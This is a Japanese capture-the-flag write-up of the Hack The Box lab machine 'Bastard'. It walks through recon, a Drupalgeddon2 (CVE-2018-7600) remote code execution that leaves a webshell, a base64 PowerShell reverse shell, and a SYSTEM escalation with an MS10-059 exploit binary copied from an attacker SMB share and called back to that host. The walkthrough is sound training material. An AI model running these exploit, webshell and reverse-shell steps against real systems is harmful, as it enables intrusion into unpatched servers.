# Bastard

| | |
|---|---|
| OS | Windows Server 2008 R2 |
| Difficulty | Medium |
| 攻略日 | 2022-09-04 |
| 主要テクニック | Drupal 7 (Drupalgeddon2) RCE / MS10-059 によるカーネル権限昇格 |

> 注記: OneNote上の表記は "Basterd" ですが、HTBの正式名は "Bastard" です。このページの画像は作成当時 imgur への外部リンクで記録していたため、本リポジトリには含まれていません（リンク切れの可能性あり）。

## Summary

Drupal 7.54 が動作しており、Drupalgeddon2 (CVE-2018-7600) の RCE 脆弱性を持つ。exploit-db の PoC を改変してRCEを獲得、PowerShellのリバースシェルを取得する。対象は未パッチの Windows Server 2008 R2 のため、MS10-059 (Chimichurri) のカーネル脆弱性で `nt authority\system` に昇格する。

## Recon

### nmap

```
$ sudo nmap -sSVC 10.10.10.9
PORT      STATE SERVICE VERSION
80/tcp    open  http    Microsoft IIS httpd 7.5
|_http-generator: Drupal 7 (http://drupal.org)
135/tcp   open  msrpc   Microsoft Windows RPC
49154/tcp open  msrpc   Microsoft Windows RPC
```

IIS 7.5 上で Drupal 7 が動作。`robots.txt` に `CHANGELOG.txt` 等のDrupal標準ファイルが見える。

### whatweb

```
$ whatweb 10.10.10.9
Drupal, HTTPServer[Microsoft-IIS/7.5], JQuery, MetaGenerator[Drupal 7 ...]
```

## Foothold

### Drupal 7 RCE (Drupalgeddon2)

Drupal 7 の RCE を exploit-db で検索し、`41564`（Drupalgeddon2, CVE-2018-7600）を使用。PoCの対象パラメータを書き換える。

```php
$url = 'http://10.10.10.9';
$endpoint_path = '/rest';
$endpoint = 'rest_endpoint';
```

実行すると `user.json` / `session.json` が出力される。Cookieマネージャで `session.json` のセッションCookieをセットして再読込すると、作成済みアカウントの管理画面に入れる。PoCが設置したWebシェルに `cmd` パラメータでOSコマンドを渡す。

```
GET /dixuSOspsOUU.php?cmd=dir
```

> 補足: Drupalgeddon2 は Drupal のフォームAPI配列キー (`#` で始まるプロパティ) の処理不備を突き、認証なしで任意コードを実行する。Drupal 7.x / 8.x 広範囲に影響する重大脆弱性。CHANGELOG.txt でのバージョン特定 → 既知CVE照合が王道。

### リバースシェル

base64エンコードした PowerShell リバースシェルを `cmd` 経由で実行し、シェルを取得。

```
powershell -e JABjAGwAaQBlAG4AdAAgAD0A...  (PowerShell reverse shell / base64)
```

```
$ rlwrap nc -nlvp 1234
PS C:\inetpub\drupal-7.54>
```

`C:\Users\dimitris\Desktop\user.txt` を取得。

user flag: `<REDACTED>`

## Privilege Escalation

### OS情報の確認

```
systeminfo
Host Name:   BASTARD
OS Name:     Microsoft Windows Server 2008 R2 Datacenter
OS Version:  6.1.7600 N/A Build 7600
Hotfix(s):   N/A
```

Build 7600（SP未適用）で Hotfix が1つも当たっていない。カーネルエクスプロイトが通る典型的な状態。

### exploit suggester

```
$ python2 windows-exploit-suggester.py --database 2022-09-03-mssb.xls \
  --systeminfo basterd_systeminfo.txt
[+] windows version identified as 'Windows 2008 R2 64-bit'
[M] MS10-059 ...
```

MS10-059 (Chimichurri) を選択。

### MS10-059 で SYSTEM 昇格

[SecWiki/windows-kernel-exploits](https://github.com/SecWiki/windows-kernel-exploits) の MS10-059 バイナリを使用。impacket-smbserver でKaliにSMB共有を立て、Windowsから取得する。

```
# Kali
$ impacket-smbserver kali ./ -smb2support

# Windows
copy \\10.10.14.9\kali\MS10-059.exe MS-10-059.exe
```

nc で待ち受けてからエクスプロイトを実行（引数はKaliのIPとポート）。

```
$ rlwrap nc -nlvp 123
# Windows
.\MS-10-059.exe 10.10.14.9 123
```

SYSTEMシェルを取得。

```
whoami
nt authority\system
```

> 補足: Hotfixが空の古いWindowsはカーネルエクスプロイト一択になりやすい。`systeminfo` → windows-exploit-suggester でビルドとパッチ状況を突き合わせ、該当するMSxx-xxxのPoCを選ぶ流れを押さえておく。SMB共有経由のファイル転送 (impacket-smbserver) はWindows標準コマンドだけで完結するので便利。

root flag: `<REDACTED>`

## Lessons Learned

- CMS（Drupal/WordPress等）は `CHANGELOG.txt` や generator メタでバージョンが割れると、既知CVEへ直結する。バージョン特定を最優先に。
- `systeminfo` の Hotfix 欄が空＝カーネルエクスプロイトが通る合図。windows-exploit-suggester でMS番号を特定。
- Windowsへのファイル転送は impacket-smbserver + `copy \\IP\share\file` が手堅い。
- PoCは多くの場合そのまま動かず、ターゲットURL・コールバック先など最小限のパラメータ改変が必要。
